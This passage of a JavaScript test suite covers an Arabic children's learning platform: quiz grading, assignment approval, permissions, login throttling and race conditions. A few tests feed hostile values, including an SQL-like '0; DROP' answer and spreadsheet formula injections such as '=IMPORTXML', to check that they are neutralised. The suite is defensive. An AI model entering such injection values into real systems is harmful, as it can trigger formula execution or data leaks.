  t.call('startUpload', { name: 'a', mime: 'text/html', kind: 'audio' }, tok.teacher); assert.strictEqual(type(), 'audio/mpeg');
  t.call('startUpload', { name: 'a', mime: 'image/svg+xml', kind: 'image' }, tok.teacher); assert.strictEqual(type(), 'image/jpeg');
  t.call('startUpload', { name: 'a', mime: 'audio/x-m4a', kind: 'audio' }, tok.teacher); assert.strictEqual(type(), 'audio/x-m4a');
  t.call('startUpload', { name: 'a', mime: 'image/png', kind: 'image' }, tok.teacher); assert.strictEqual(type(), 'image/png');
});

test('أمن: أرقام رمز المعلمة في البوت لا تُحفظ في الشيت (BotState)', () => {
  const { t, send, B } = botSetup();
  send(55, 'مرحبا'); send(55, 'الفصل الأول'); send(55, 'المعلمة');
  for (const d of '4826') send(55, d);
  assert.ok(!t.sheets.BotState._data.some(r => r.some(v => /4826|"pin":"\d/.test(String(v)))), 'pin digits not in sheet');
  for (const d of '15') send(55, d);
  send(55, B.OK);
  assert.strictEqual(String(t.g.rows_('Users').find(u => u.user_id === 'T1').telegram_id), '55');
});

test('أمن: البوت — الأدمن التي صارت معلمة لا تكمل إضافة محتوى الرحلة', () => {
  const { t, tok, send, B } = botSetup();
  t.call('seedProphets', { list: SEED }, tok.admin);
  send(1, '/start ' + t.call('tgLinkToken', {}, tok.admin).data.url.split('=')[1]);
  send(1, B.JOURNEY); send(1, 'نوح');
  t.call('setRole', { user_id: 'T1', role: 'teacher' }, tok.superadmin);
  send(1, 'نص بعد سحب الصلاحية');
  assert.strictEqual(t.g.rows_('ProphetContent').length, 0);
});

// ===== المرحلة 7: الاختبارات والواجبات =====
function quizSetup() {
  const t = setup();
  const tok = { kid: t.login({ user_id: 'S1', pin: '1111' }), kid2: t.login({ user_id: 'S2', pin: '2222' }),
    teacher: t.login({ name: 'معلمة ثانية', pin: '222222' }), admin: t.login({ name: 'المعلمة', pin: '482615' }), superadmin: t.login({ name: 'م.احمد', pin: '987654' }) };
  const Q = [
    { text: 'من صنع السفينة؟', options: ['سيدنا نوح', 'سيدنا موسى', '', ''], correct: 0 },
    { text: 'كم سنة دعا قومه؟', options: ['100', '', '950', '50'], correct: 2 }
  ];
  const mk = (who = 'teacher', extra = {}) => { const r = t.call('saveQuiz', { title: 'اختبار نوح', prophet_id: 'nuh', questions: Q, ...extra }, tok[who]); assert.ok(r.ok, JSON.stringify(r)); return r.data; };
  return { t, tok, Q, mk };
}

test('اختبار: المعلمة تنشئ مسودة، والأدمن فقط تنشر، والطفل لا يرى المسودة', () => {
  const { t, tok, mk } = quizSetup();
  const id = mk();
  assert.strictEqual(t.call('quizzes', {}, tok.kid).data.length, 0);
  assert.ok(!t.call('quiz', { quiz_id: id }, tok.kid).ok, 'kid cannot open a draft');
  assert.ok(!t.call('setQuizStatus', { quiz_id: id, status: 'published' }, tok.teacher).ok, 'teacher cannot publish');
  assert.ok(t.call('setQuizStatus', { quiz_id: id, status: 'published' }, tok.admin).ok);
  const list = t.call('quizzes', { prophet_id: 'nuh' }, tok.kid).data;
  assert.strictEqual(list.length, 1); assert.strictEqual(list[0].count, 2); assert.strictEqual(list[0].mine, null);
  assert.strictEqual(t.call('quizzes', { prophet_id: 'musa' }, tok.kid).data.length, 0);
  // الخيار الفارغ يُحذف والإجابة الصحيحة تتبع مكانها الجديد
  const full = t.call('quiz', { quiz_id: id }, tok.teacher).data;
  assert.deepStrictEqual(full.questions[1].options, ['100', '950', '50']);
  assert.strictEqual(full.questions[1].correct, 1);
});

test('أمن: الطفل لا يستلم الإجابة الصحيحة قبل الحل', () => {
  const { t, tok, mk } = quizSetup();
  const id = mk(); t.call('setQuizStatus', { quiz_id: id, status: 'published' }, tok.admin);
  const r = t.call('quiz', { quiz_id: id }, tok.kid);
  assert.ok(r.ok);
  assert.ok(r.data.questions.every(q => !('correct' in q)), JSON.stringify(r.data));
  assert.ok(!JSON.stringify(r.data).includes('"correct"'));
});

test('اختبار: التصحيح في الخلفية، والنجوم مرة واحدة على أول محاولة', () => {
  const { t, tok, mk } = quizSetup();
  const id = mk(); t.call('setQuizStatus', { quiz_id: id, status: 'published' }, tok.admin);
  const qs = t.call('quiz', { quiz_id: id }, tok.kid).data.questions;
  const pts = (u) => t.g.rows_('Points').filter(p => p.user_id === u).reduce((s, p) => s + Number(p.points), 0);
  const r1 = t.call('submitQuiz', { quiz_id: id, answers: { [qs[0].question_id]: 0, [qs[1].question_id]: 0 } }, tok.kid).data;
  assert.strictEqual(r1.score, 1); assert.strictEqual(r1.total, 2); assert.strictEqual(r1.stars, 10); assert.ok(r1.first);
  assert.strictEqual(r1.review[1].correct, 1); assert.strictEqual(r1.review[1].ok, false);
  assert.strictEqual(pts('S1'), 10);
  // محاولة ثانية كاملة: تدريب فقط، لا نجوم ولا نتيجة جديدة
  const r2 = t.call('submitQuiz', { quiz_id: id, answers: { [qs[0].question_id]: 0, [qs[1].question_id]: 1 } }, tok.kid).data;
  assert.strictEqual(r2.score, 2); assert.strictEqual(r2.stars, 0); assert.ok(!r2.first); assert.strictEqual(r2.best.score, 1);
  assert.strictEqual(pts('S1'), 10);
  assert.strictEqual(t.g.rows_('Results').length, 1);
  assert.deepStrictEqual(t.call('quizzes', {}, tok.kid).data[0].mine, { score: 1, total: 2, stars: 10 });
  // إجابات عبثية لا تُحسب
  const r3 = t.call('submitQuiz', { quiz_id: id, answers: { [qs[0].question_id]: '0; DROP', [qs[1].question_id]: 9 } }, tok.kid2).data;
  assert.strictEqual(r3.score, 0); assert.strictEqual(r3.stars, 0);
  // المعلمة تجرّب بدون تسجيل
  const rt = t.call('submitQuiz', { quiz_id: id, answers: {} }, tok.teacher).data;
  assert.ok(!rt.first); assert.strictEqual(t.g.rows_('Results').length, 2);
});

test('اختبار: النتائج للمعلمة لكل طفل وكل سؤال، ولا تعديل للأسئلة بعد الحل', () => {
  const { t, tok, mk } = quizSetup();
  const id = mk(); t.call('setQuizStatus', { quiz_id: id, status: 'published' }, tok.admin);
  const qs = t.call('quiz', { quiz_id: id }, tok.kid).data.questions;
  t.call('submitQuiz', { quiz_id: id, answers: { [qs[0].question_id]: 0, [qs[1].question_id]: 1 } }, tok.kid);
  const r = t.call('quizResults', { quiz_id: id }, tok.teacher);
  assert.ok(r.ok, JSON.stringify(r));
  assert.strictEqual(r.data.kids[0].user_id, 'S1'); assert.deepStrictEqual(r.data.kids[0].answers, [0, 1]);
  assert.strictEqual(r.data.kids[1].done, false);
  assert.deepStrictEqual(r.data.per, [{ right: 1, answered: 1 }, { right: 1, answered: 1 }]);
  assert.ok(!t.call('quizResults', { quiz_id: id }, tok.kid).ok, 'kid cannot see results');
  assert.ok(!t.call('saveQuiz', { quiz_id: id, title: 'x', questions: [{ text: 'a', options: ['1', '2'], correct: 0 }] }, tok.admin).ok);
});

test('اختبار: تحقق المدخلات وحذف المسودة والمنشور', () => {
  const { t, tok, mk } = quizSetup();
  const bad = (questions) => t.call('saveQuiz', { title: 'x', questions }, tok.teacher).error;
  assert.match(bad([]), /سؤالًا واحدًا/);
  assert.match(bad([{ text: '', options: ['a', 'b'], correct: 0 }]), /نص السؤال/);
  assert.match(bad([{ text: 'س', options: ['a', ''], correct: 0 }]), /اختيارين/);
  assert.match(bad([{ text: 'س', options: ['a', 'b', ''], correct: 2 }]), /الإجابة الصحيحة/);
  assert.match(bad(Array.from({ length: 31 }, () => ({ text: 'س', options: ['a', 'b'], correct: 0 }))), /30/);
  const id = mk();
  assert.ok(t.call('saveQuiz', { quiz_id: id, title: 'معدّل', questions: [{ text: 'س', options: ['a', 'b'], correct: 1 }] }, tok.teacher).ok);
  assert.strictEqual(t.g.rows_('Questions').filter(q => q.quiz_id === id).length, 1);
  t.call('setQuizStatus', { quiz_id: id, status: 'published' }, tok.admin);
  assert.match(t.call('saveQuiz', { quiz_id: id, title: 'x', questions: [{ text: 'س', options: ['a', 'b'], correct: 1 }] }, tok.teacher).error, /للأدمن/);
  assert.match(t.call('deleteQuiz', { quiz_id: id }, tok.teacher).error, /الأدمن/);
  assert.ok(t.call('deleteQuiz', { quiz_id: id }, tok.admin).ok);
  assert.strictEqual(t.g.rows_('Questions').length, 0);
});

test('أمن: اختبار/واجب فصل آخر لا يُفتح ولا يُحل (IDOR)، وصورة السؤال من ملفات المنصة فقط', () => {
  const { t, tok, mk } = quizSetup();
  const id = mk(); t.call('setQuizStatus', { quiz_id: id, status: 'published' }, tok.admin);
  t.sheets.Classes.appendRow(['C2', 'فصل آخر', 'T9', 'OTHER2', 'x']);
  t.sheets.Users.appendRow(['S9', 'student', 'غريب', 'C2', '', t.g.hashPin_('9999'), '', '', '', true, 'x']);
  const k9 = t.login({ user_id: 'S9', pin: '9999' });
  assert.ok(!t.call('quiz', { quiz_id: id }, k9).ok);
  assert.ok(!t.call('submitQuiz', { quiz_id: id, answers: {} }, k9).ok);
  assert.strictEqual(t.call('quizzes', {}, k9).data.length, 0);
  const w = t.call('saveAssignment', { title: 'احفظ الفاتحة' }, tok.teacher).data;
  assert.ok(!t.call('markAssignment', { assignment_id: w, done: true }, k9).ok);
  assert.ok(!t.call('reviewAssignment', { assignment_id: w, user_id: 'S9', approve: true }, tok.teacher).ok, 'kid of another class');
  const img = t.call('saveQuiz', { title: 'x', questions: [{ text: 'س', options: ['a', 'b'], correct: 0, image_file_id: 'ext-private' }] }, tok.teacher);
  assert.ok(!img.ok && /ملفات المنصة/.test(img.error));
  assert.ok(t.call('saveQuiz', { title: 'x', questions: [{ text: 'س', options: ['a', 'b'], correct: 0, image_file_id: 'img1' }] }, tok.teacher).ok);
  // حقن صيغة في نص السؤال يُخزَّن نصًا
  t.call('saveQuiz', { title: '=IMPORTXML("x")', questions: [{ text: '=HYPERLINK("x")', options: ['+1', '-2'], correct: 0 }] }, tok.teacher);
  assert.ok(t.sheets.Quizzes._data.some(r => r.includes("'=IMPORTXML(\"x\")")));
  assert.ok(t.sheets.Questions._data.some(r => r.includes("'=HYPERLINK(\"x\")") && r.includes("'+1")));
});

test('واجب: الطفل يضع «أنجزت»، والمعلمة تعتمد فيأخذ 15 نجمة مرة واحدة، والإرجاع يسحبها', () => {
  const { t, tok } = quizSetup();
  const pts = () => t.g.rows_('Points').filter(p => p.user_id === 'S1').reduce((s, p) => s + Number(p.points), 0);
  assert.match(t.call('saveAssignment', { title: '' }, tok.teacher).error, /عنوان/);
  assert.match(t.call('saveAssignment', { title: 'x', due: 'غدًا' }, tok.teacher).error, /تاريخ/);
  const w = t.call('saveAssignment', { title: 'احفظ سورة الفاتحة', details: 'مع التجويد', due: '2026-11-20', prophet_id: 'muhammad' }, tok.teacher).data;
  let mine = t.call('assignments', {}, tok.kid).data[0];
  assert.strictEqual(mine.status, ''); assert.strictEqual(mine.due, '2026-11-20');
  assert.ok(!t.call('markAssignment', { assignment_id: w, done: true }, tok.teacher).ok, 'teacher cannot mark');
  assert.strictEqual(t.call('markAssignment', { assignment_id: w, done: true }, tok.kid).data, 'done');
  assert.strictEqual(t.call('markAssignment', { assignment_id: w, done: true }, tok.kid).data, 'done');
  assert.strictEqual(t.g.rows_('Submissions').length, 1);
  const list = t.call('assignments', {}, tok.teacher).data[0];
  assert.strictEqual(list.done, 1); assert.strictEqual(list.kids, 2);
  assert.ok(!t.call('reviewAssignment', { assignment_id: w, user_id: 'S1', approve: true }, tok.kid).ok);
  t.call('reviewAssignment', { assignment_id: w, user_id: 'S1', approve: true }, tok.teacher);
  t.call('reviewAssignment', { assignment_id: w, user_id: 'S1', approve: true }, tok.teacher);
  assert.strictEqual(pts(), 15);
  assert.match(t.call('markAssignment', { assignment_id: w, done: false }, tok.kid).error, /اعتمدته/);
  t.call('reviewAssignment', { assignment_id: w, user_id: 'S1', approve: false }, tok.teacher);
  assert.strictEqual(pts(), 0);
  assert.strictEqual(t.call('assignments', {}, tok.kid).data[0].status, 'returned');
  // اعتماد مباشر لطفل لم يضع «أنجزت»
  t.call('reviewAssignment', { assignment_id: w, user_id: 'S2', approve: true }, tok.teacher);
  const st = t.call('assignmentStatus', { assignment_id: w }, tok.teacher).data.kids;
  assert.deepStrictEqual(st.map(k => k.status).sort(), ['approved', 'returned']);
  assert.ok(t.call('deleteAssignment', { assignment_id: w }, tok.teacher).ok);
  assert.strictEqual(t.g.rows_('Submissions').length, 0);
});

test('الاختبارات والواجبات: المعاينة («عرض كـ») لا تحل ولا تعتمد', () => {
  const { t, tok, mk } = quizSetup();
  const id = mk(); t.call('setQuizStatus', { quiz_id: id, status: 'published' }, tok.admin);
  const as = t.call('viewAs', { user_id: 'S1' }, tok.superadmin);
  assert.ok(as.ok, JSON.stringify(as));
  const r = t.call('submitQuiz', { quiz_id: id, answers: {} }, as.data.token);
  assert.ok(!r.ok && /المعاينة/.test(r.error));
});

// يحاكي طلبًا متزامنًا: بعد أول قراءة لجدول Submissions (وقبل الكتابة) يمر طلب آخر في المنتصف
function raceOn(t, fn) {
  const sh = t.sheets.Submissions, orig = sh.getDataRange; let fired = false;
  sh.getDataRange = () => { if (fired) return orig(); fired = true; const v = orig().getValues(); fn(); return { getValues: () => v }; };
  return () => { sh.getDataRange = orig; };
}
test('أمن: ضغطتا «اعتماد» متزامنتان لا تعطيان نجوم الواجب مرتين (سباق)', () => {
  const { t, tok } = quizSetup();
  const pts = () => t.g.rows_('Points').filter(p => p.user_id === 'S1').reduce((s, p) => s + Number(p.points), 0);
  const w = t.call('saveAssignment', { title: 'احفظ الفاتحة' }, tok.teacher).data;
  const undo = raceOn(t, () => t.call('reviewAssignment', { assignment_id: w, user_id: 'S1', approve: true }, tok.admin));
  t.call('reviewAssignment', { assignment_id: w, user_id: 'S1', approve: true }, tok.teacher);
  undo();
  t.call('reviewAssignment', { assignment_id: w, user_id: 'S1', approve: true }, tok.teacher);
  assert.strictEqual(pts(), 15);
  assert.strictEqual(t.lock.held, 0, 'lock released');
});

test('أمن: الطفل لا يمسح الاعتماد بسباق «أنجزت/إلغاء» ليأخذ النجوم مرة ثانية', () => {
  const { t, tok } = quizSetup();
  const pts = () => t.g.rows_('Points').filter(p => p.user_id === 'S1').reduce((s, p) => s + Number(p.points), 0);
  const w = t.call('saveAssignment', { title: 'احفظ الفاتحة' }, tok.teacher).data;
  t.call('markAssignment', { assignment_id: w, done: true }, tok.kid);
  // المعلمة تعتمد بين قراءة الطفل وحذفه للصف
  const undo = raceOn(t, () => t.call('reviewAssignment', { assignment_id: w, user_id: 'S1', approve: true }, tok.teacher));
  t.call('markAssignment', { assignment_id: w, done: false }, tok.kid);
  undo();
  t.call('reviewAssignment', { assignment_id: w, user_id: 'S1', approve: true }, tok.teacher);
  assert.strictEqual(pts(), 15);
  assert.strictEqual(t.g.rows_('Points').filter(p => p.user_id === 'S1').length, 1);
});

test('أمن: تبديل «أنجزت» له حد (لا كتابات لا نهائية على الشيت)', () => {
  const { t, tok } = quizSetup();
  const w = t.call('saveAssignment', { title: 'احفظ الفاتحة' }, tok.teacher).data;
  let last;
  for (let i = 0; i < 61; i++) last = t.call('markAssignment', { assignment_id: w, done: i % 2 === 0 }, tok.kid);
  assert.ok(!last.ok && /طلبات كثيرة/.test(last.error), JSON.stringify(last));
});

test('أمن: طلب منفوخ لا يُسقط سطر سجل العمليات (لا تهرّب من التدقيق)', () => {
  const { t, tok, mk } = quizSetup();
  const id = mk();
  // الخلية الحقيقية حدها 50 ألف حرف وإلا يفشل appendRow
  const sh = t.sheets.AuditLog, orig = sh.appendRow;
  sh.appendRow = (row) => { if (row.some(c => String(c).length > 50000)) throw new Error('cell too big'); return orig(row); };
  assert.ok(t.call('deleteQuiz', { quiz_id: id, pad: 'x'.repeat(60000) }, tok.teacher).ok);
  assert.ok(t.g.rows_('AuditLog').some(r => r.action === 'deleteQuiz' && r.target_id === id));
});

// ===== قرارات م. أحمد بعد المرحلة 7 =====
test('واجب: صاحبته فقط (ومن شاركته معها والأدمن) تعدّله وتتابعه وتعتمده', () => {
  const t = setup();
  t.sheets.Users.appendRow(['T3', 'teacher', 'معلمة ثالثة', 'C1', '', t.g.hashPin_('333333'), '', '', '', true, 'x']);
  const tok = { t2: t.login({ name: 'معلمة ثانية', pin: '222222' }), t3: t.login({ name: 'معلمة ثالثة', pin: '333333' }), admin: t.login({ name: 'المعلمة', pin: '482615' }), kid: t.login({ user_id: 'S1', pin: '1111' }) };
  const teachers = t.call('classTeachers', {}, tok.t2).data.map(x => x.user_id).sort();
  assert.deepStrictEqual(teachers, ['T1', 'T3']);
  assert.ok(!t.call('classTeachers', {}, tok.kid).ok);
  // مشاركة مع طالب أو معلمة غير موجودة تُتجاهل
  const w = t.call('saveAssignment', { title: 'احفظ الفاتحة', helpers: ['S1', 'nope', 'T2'] }, tok.t2).data;
  assert.strictEqual(t.g.rows_('Assignments')[0].helpers, '');
  const list3 = t.call('assignments', {}, tok.t3).data[0];
  assert.strictEqual(list3.can_manage, false); assert.strictEqual(list3.created_by_name, 'معلمة ثانية');
  assert.match(t.call('reviewAssignment', { assignment_id: w, user_id: 'S1', approve: true }, tok.t3).error, /لمعلمة أخرى/);
  assert.ok(!t.call('assignmentStatus', { assignment_id: w }, tok.t3).ok);
  assert.ok(!t.call('deleteAssignment', { assignment_id: w }, tok.t3).ok);
  assert.ok(!t.call('saveAssignment', { assignment_id: w, title: 'x' }, tok.t3).ok);
  // الأدمن تدير كل واجبات الفصل
  assert.ok(t.call('assignmentStatus', { assignment_id: w }, tok.admin).ok);
  // صاحبته تشاركه مع T3 فتصير تديره، والمشارَكة لا تغيّر المشاركة
  assert.ok(t.call('saveAssignment', { assignment_id: w, title: 'احفظ الفاتحة', helpers: ['T3'] }, tok.t2).ok);
  assert.strictEqual(t.call('assignments', {}, tok.t3).data[0].can_manage, true);
  assert.ok(t.call('reviewAssignment', { assignment_id: w, user_id: 'S1', approve: true }, tok.t3).ok);
  t.call('saveAssignment', { assignment_id: w, title: 'احفظ الفاتحة', helpers: [] }, tok.t3);
  assert.strictEqual(t.g.rows_('Assignments')[0].helpers, 'T3');
  // المشارَكة لا تحذف الواجب
  assert.match(t.call('deleteAssignment', { assignment_id: w }, tok.t3).error, /لصاحبته أو الأدمن/);
  // حفظ التصحيح بدون تغيير في الأسئلة لا يرسل إشعارات
});

test('الجنس: المعلمة تحدد ولد/بنت، ويرجع مع الدخول وقائمة الطلاب', () => {
  const t = setup();
  const tt = t.login({ name: 'معلمة ثانية', pin: '222222' });
  const id = t.call('addStudent', { name: 'فاطمة', pin: '1234', gender: 'f' }, tt).data.user_id;
  t.call('addStudent', { name: 'عمر', pin: '1234', gender: 'x' }, tt);
  const st = t.call('students', {}, tt).data;
  assert.strictEqual(st.find(s => s.name === 'فاطمة').gender, 'f');
  assert.strictEqual(st.find(s => s.name === 'عمر').gender, 'm');
  assert.strictEqual(st.find(s => s.name === 'يوسف').gender, 'm'); // القدامى بلا قيمة = ولد
  const r = t.call('login', { user_id: id, pin: '1234' });
  assert.strictEqual(r.data.user.gender, 'f');
  t.call('updateStudent', { user_id: id, gender: 'm' }, tt);
  assert.strictEqual(t.call('login', { user_id: id, pin: '1234' }).data.user.gender, 'm');
});

test('تصحيح سؤال بعد الحل: للأدمن فقط بنفس عدد الأسئلة، ويُعاد التصحيح بفرق النجوم ويصل إشعار للطفل', () => {
  const t = setup();
  const tok = { kid: t.login({ user_id: 'S1', pin: '1111' }), kid2: t.login({ user_id: 'S2', pin: '2222' }), teacher: t.login({ name: 'معلمة ثانية', pin: '222222' }), admin: t.login({ name: 'المعلمة', pin: '482615' }) };
  const Q = [{ text: 'س١', options: ['أ', 'ب'], correct: 0 }, { text: 'س٢', options: ['أ', 'ب'], correct: 0 }];
  const id = t.call('saveQuiz', { title: 'اختبار', questions: Q }, tok.teacher).data;
  t.call('setQuizStatus', { quiz_id: id, status: 'published' }, tok.admin);
  const qs = t.call('quiz', { quiz_id: id }, tok.kid).data.questions;
  // يوسف أجاب الثاني بـ«ب» (كان خطأ)، ومريم أجابت الاثنين صح
  t.call('submitQuiz', { quiz_id: id, answers: { [qs[0].question_id]: 0, [qs[1].question_id]: 1 } }, tok.kid);
  t.call('submitQuiz', { quiz_id: id, answers: { [qs[0].question_id]: 0, [qs[1].question_id]: 0 } }, tok.kid2);
  const pts = (u) => t.g.rows_('Points').filter(p => p.user_id === u).reduce((s, p) => s + Number(p.points), 0);
  assert.strictEqual(pts('S1'), 10); assert.strictEqual(pts('S2'), 20);
  const fixed = [Q[0], { text: 'س٢ (مصحّح)', options: ['أ', 'ب'], correct: 1 }];
  assert.match(t.call('saveQuiz', { quiz_id: id, title: 'اختبار', questions: fixed }, tok.teacher).error, /للأدمن/);
  assert.match(t.call('saveQuiz', { quiz_id: id, title: 'اختبار', questions: [Q[0]] }, tok.admin).error, /بدون إضافة أو حذف/);
  const r = t.call('saveQuiz', { quiz_id: id, title: 'اختبار', questions: fixed }, tok.admin);
  assert.ok(r.ok, JSON.stringify(r));
  // نفس معرّفات الأسئلة
  assert.deepStrictEqual(t.call('quiz', { quiz_id: id }, tok.kid).data.questions.map(q => q.question_id), qs.map(q => q.question_id));
  assert.strictEqual(pts('S1'), 20); assert.strictEqual(pts('S2'), 10);
  const res = t.g.rows_('Results');
  assert.deepStrictEqual(res.map(x => [x.user_id, Number(x.score), Number(x.stars)]).sort(), [['S1', 2, 20], ['S2', 1, 10]]);
  const n1 = t.call('notices', {}, tok.kid).data;
  assert.strictEqual(n1.length, 1); assert.match(n1[0].text, /خطأ من عندنا، مش منك. نتيجتك الآن ٢ من ٢، وزادت نجومك بـ١٠/);
  assert.match(t.call('notices', {}, tok.kid2).data[0].text, /وتغيّرت نجومك بـ١٠ بسبب التصحيح/);
  // الطفل يقرأ إشعاره فقط
  assert.ok(!t.call('readNotice', { notice_id: n1[0].notice_id }, tok.kid2).ok);
  assert.ok(t.call('readNotice', { notice_id: n1[0].notice_id }, tok.kid).ok);
  assert.strictEqual(t.call('notices', {}, tok.kid).data.length, 0);
  assert.deepStrictEqual(t.call('quizzes', {}, tok.kid).data[0].mine, { score: 2, total: 2, stars: 20 });
});

test('أمن: تصحيح الأدمن متزامنًا مع حل طفل لا يترك له نجوم المفتاح الخاطئ، وتكراره لا يضاعف النجوم', () => {
  const t = setup();
  const tok = { kid: t.login({ user_id: 'S1', pin: '1111' }), kid2: t.login({ user_id: 'S2', pin: '2222' }), admin: t.login({ name: 'المعلمة', pin: '482615' }) };
  const Q = [{ text: 'س١', options: ['أ', 'ب'], correct: 0 }, { text: 'س٢', options: ['أ', 'ب'], correct: 0 }];
  const id = t.call('saveQuiz', { title: 'اختبار', questions: Q }, tok.admin).data;
  t.call('setQuizStatus', { quiz_id: id, status: 'published' }, tok.admin);
  const qs = t.call('quiz', { quiz_id: id }, tok.kid).data.questions;
  // مريم حلّته أولًا فصار «محلولًا» (التصحيح يكون في مكانه)
  t.call('submitQuiz', { quiz_id: id, answers: { [qs[0].question_id]: 0, [qs[1].question_id]: 1 } }, tok.kid2);
  const fixed = [Q[0], { text: 'س٢', options: ['أ', 'ب'], correct: 1 }];
  // طلب الأدمن يصل بينما طلب يوسف قرأ الأسئلة القديمة: لو القراءة خارج القفل يُنفَّذ التصحيح فورًا (سباق)،
  // ولو داخل القفل ينتظر التصحيح حتى ينتهي طلب الطفل
  const Qs = t.sheets.Questions, orig = Qs.getDataRange;
  let armed = true, deferred = false;
  Qs.getDataRange = () => {
    const r = orig(), v = r.getValues();
    if (armed) {
      armed = false;
      if (t.lock.held) deferred = true;
      else assert.ok(t.call('saveQuiz', { quiz_id: id, title: 'اختبار', questions: fixed }, tok.admin).ok);
    }
    return { getValues: () => v };
  };
  t.call('submitQuiz', { quiz_id: id, answers: { [qs[0].question_id]: 0, [qs[1].question_id]: 0 } }, tok.kid);
  Qs.getDataRange = orig;
  if (deferred) assert.ok(t.call('saveQuiz', { quiz_id: id, title: 'اختبار', questions: fixed }, tok.admin).ok);
  const pts = (u) => t.g.rows_('Points').filter(p => p.user_id === u).reduce((s, p) => s + Number(p.points), 0);
  // بالمفتاح الصحيح: يوسف أصاب سؤالًا واحدًا (١٠ نجوم)، ومريم أصابت الاثنين (٢٠)
  assert.strictEqual(pts('S1'), 10); assert.strictEqual(pts('S2'), 20);
  // إعادة الحفظ نفسه لا تغيّر النجوم
  assert.ok(t.call('saveQuiz', { quiz_id: id, title: 'اختبار', questions: fixed }, tok.admin).ok);
  assert.ok(t.call('saveQuiz', { quiz_id: id, title: 'اختبار', questions: fixed }, tok.admin).ok);
  assert.strictEqual(pts('S1'), 10); assert.strictEqual(pts('S2'), 20);
  assert.strictEqual(t.lock.held, 0);
  // وضع «عرض كـ»: المطوّر لا يعلّم إشعار الطفل مقروءًا
  const sup = t.login({ name: 'م.احمد', pin: '987654' });
  const va = t.call('viewAs', { user_id: 'S1' }, sup).data.token;
  const n = t.call('notices', {}, va).data;
  assert.ok(n.length > 0);
  assert.ok(!t.call('readNotice', { notice_id: n[0].notice_id }, va).ok);
});

test('تصحيح سؤال محلول: لا يُحذف اختيار (الإجابات بالرقم)، و«me» يرجع الجنس الحالي', () => {
  const t = setup();
  const tok = { kid: t.login({ user_id: 'S1', pin: '1111' }), teacher: t.login({ name: 'معلمة ثانية', pin: '222222' }), admin: t.login({ name: 'المعلمة', pin: '482615' }) };
  const id = t.call('saveQuiz', { title: 'ا', questions: [{ text: 'س', options: ['أ', 'ب', 'ج'], correct: 2 }] }, tok.teacher).data;
  t.call('setQuizStatus', { quiz_id: id, status: 'published' }, tok.admin);
  const q = t.call('quiz', { quiz_id: id }, tok.kid).data.questions[0];
  t.call('submitQuiz', { quiz_id: id, answers: { [q.question_id]: 2 } }, tok.kid);
  const r = t.call('saveQuiz', { quiz_id: id, title: 'ا', questions: [{ text: 'س', options: ['أ', '', 'ج'], correct: 2 }] }, tok.admin);
  assert.ok(!r.ok && /لا يُضاف اختيار ولا يُحذف/.test(r.error), JSON.stringify(r));
  assert.ok(t.call('saveQuiz', { quiz_id: id, title: 'ا', questions: [{ text: 'س', options: ['أ', 'ب مصحّح', 'ج'], correct: 2 }] }, tok.admin).ok);
  assert.strictEqual(t.call('me', {}, tok.kid).data.gender, 'm');
  t.call('updateStudent', { user_id: 'S1', gender: 'f' }, tok.teacher);
  assert.strictEqual(t.call('me', {}, tok.kid).data.gender, 'f');
});

test('إظهار/إخفاء الأنبياء مرة واحدة (الكل أو المحدد) للأدمن فقط', () => {
  const t = setup();
  const tok = { admin: t.login({ name: 'المعلمة', pin: '482615' }), teacher: t.login({ name: 'معلمة ثانية', pin: '222222' }) };
  t.call('seedProphets', { list: SEED }, tok.admin);
  const vis = () => t.g.rows_('Prophets').filter(r => r.visible === true || String(r.visible).toUpperCase() === 'TRUE').map(r => r.prophet_id);
  const all = t.g.rows_('Prophets').map(r => r.prophet_id);
  assert.ok(!t.call('setProphetsVisible', { all: true, visible: false }, tok.teacher).ok);
  assert.strictEqual(t.call('setProphetsVisible', { all: true, visible: false }, tok.admin).data, all.length);
  assert.deepStrictEqual(vis(), []);
  assert.strictEqual(t.call('setProphetsVisible', { ids: [all[0], all[1], 'nope'], visible: true }, tok.admin).data, 2);
  assert.deepStrictEqual(vis(), [all[0], all[1]]);
  assert.match(t.call('setProphetsVisible', { ids: [], visible: true }, tok.admin).error, /اختاري/);
});

test('اسم المطوّر «احمد» يدخل بـ«احمد» أو «م.احمد» أو «م. احمد»، ولقب البوت «م. احمد»', () => {
  const t = setup();
  t.call('ping');
  assert.strictEqual(t.g.rows_('Users').find(u => u.role === 'superadmin').name, 'احمد');
  for (const name of ['احمد', 'م.احمد', 'م. احمد', 'أحمد']) assert.ok(t.call('login', { name, pin: '987654' }).ok, name);
  // لا يمكن إنشاء معلمة باسم يطابق المطوّر بعد حذف اللقب
  const admin = t.login({ name: 'المعلمة', pin: '482615' });
  assert.match(t.call('addTeacher', { name: 'م. احمد', pin: '123456' }, admin).error, /بنفس الاسم/);
});

test('أمن: تغيير اللقب («م.احمد»/«د/احمد»…) لا يقسم عداد التخمين لحساب المعلمة/المطوّر', () => {
  const t = setup();
  t.call('ping');
  const variants = ['احمد', 'م.احمد', 'م. احمد', 'م .احمد', 'د.احمد', 'د/احمد', 'أ.احمد', 'أ/ احمد', 'ا. احمد', 'م/احمد'];
  let locked = false;
  for (let i = 0; i < 10; i++) { const r = t.call('login', { name: variants[i], pin: '000000' }); if (/انتظر|محاولات كثيرة/.test(r.error || '')) locked = true; }
  assert.ok(locked, 'one counter for all title variants');
  assert.match(t.call('login', { name: 'م. احمد', pin: '987654' }).error, /محاولات كثيرة/);
  const keys = t.g.rows_('LoginAttempts').map(r => r.key).filter(k => /احمد/.test(k));
  assert.deepStrictEqual(keys, ['login:احمد']);
});

test('أمن: اسمان قديمان يتطابقان بعد حذف اللقب (أ. مروة / مروة) يدخل كل منهما برمزه لحسابه فقط', () => {
  const t = setup();
  t.call('ping');
  const admin = t.login({ name: 'المعلمة', pin: '482615' });
  assert.ok(t.call('addTeacher', { name: 'مروة', pin: '111111' }, admin).ok);
  // صف قديم (قبل staffName_) باسم يطابقه بعد حذف اللقب
  const row = { user_id: 'Ulegacy', role: 'teacher', name: 'أ. مروة', class_id: 'C1', avatar: '', pin_hash: t.g.hashPin_('222222'), active: true, created_at: 'x' };
  t.sheets.Users.appendRow(t.g.SCHEMA.Users.map(h => h in row ? row[h] : ''));
  const a = t.call('login', { name: 'مروة', pin: '111111' }), b = t.call('login', { name: 'أ. مروة', pin: '222222' });
  assert.ok(a.ok && b.ok);
  assert.notStrictEqual(a.data.user.user_id, b.data.user.user_id);
  assert.strictEqual(b.data.user.user_id, 'Ulegacy');
  assert.ok(!t.call('login', { name: 'مروة', pin: '333333' }).ok);
});

// ===== المرحلة 6: الصلوات والإشعارات =====
